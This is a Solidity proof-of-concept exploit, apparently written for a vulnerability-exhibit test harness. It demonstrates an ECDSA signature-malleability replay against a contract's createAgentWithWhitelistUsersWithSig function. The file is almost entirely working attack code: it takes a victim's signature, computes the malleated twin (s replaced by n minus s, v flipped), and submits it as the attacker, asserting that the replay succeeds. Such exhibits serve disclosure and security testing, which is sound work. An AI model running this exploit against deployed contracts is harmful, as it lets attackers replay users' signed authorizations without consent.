// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract SimpleNFT_9017_L03_r1 {
    mapping(uint256 => address) public ownerOf;

    function mint(address to, uint256 tokenId) external {
        ownerOf[tokenId] = to;
    }
}

contract Exploit_9017_L03_r1 is ExhibitHarness {
    uint256 private constant SECP256K1_N =
        0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;

    function malleate(bytes memory sig) private pure returns (bytes memory) {
        require(sig.length == 65, "bad sig length");
        bytes32 r;
        bytes32 s;
        uint8 v;
        assembly {
            r := mload(add(sig, 32))
            s := mload(add(sig, 64))
            v := byte(0, mload(add(sig, 96)))
        }
        uint256 s2 = SECP256K1_N - uint256(s);
        uint8 v2 = v == 27 ? 28 : 27;
        return abi.encodePacked(r, bytes32(s2), v2);
    }

    function exploit() internal override {
        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        SimpleNFT_9017_L03_r1 nft = new SimpleNFT_9017_L03_r1();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(victim, 1);
        blueprint.addWhitelistAddress(victim);

        bytes32 pid = bytes32(uint256(0x123456));
        string memory prop = "proposal";
        string memory url = "app.crestal.network";

        (bytes memory sig, address signer) = generateSignature(pid, prop, url);
        require(signer == victim, "signer mismatch");

        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsersWithSig(pid, prop, dummyAddress, url, 1, sig);

        bytes memory twin = malleate(sig);
        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)",
                pid,
                prop,
                dummyAddress,
                url,
                1,
                twin
            )
        );

        assertTrue(ok, "malleable twin replay did not succeed");
    }
}
